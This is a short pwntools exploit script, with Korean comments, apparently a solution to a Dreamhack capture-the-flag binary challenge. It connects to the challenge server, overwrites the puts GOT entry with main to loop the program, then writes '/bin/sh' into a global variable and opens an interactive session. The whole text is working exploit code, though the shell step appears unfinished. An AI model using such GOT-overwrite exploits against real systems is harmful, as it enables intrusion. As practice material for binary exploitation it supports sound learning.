from pwn import *

#p = process('./prob')
p = remote('host8.dreamhack.games', 11098)
e = ELF("./prob")

# puts@got를 main으로 덮어써서 무한 루프 생성
p.sendlineafter(b"pt: ", str(e.got['puts']).encode())
p.sendlineafter(b"input: ", p64(e.symbols['main']))

# st 변수에 "/bin/sh" 삽입 (다시 시작된 main 루프 이용)
p.sendlineafter(b"pt: ", str(0x404080).encode())
p.sendlineafter(b"input: ", b"/bin/sh")

p.interactive()
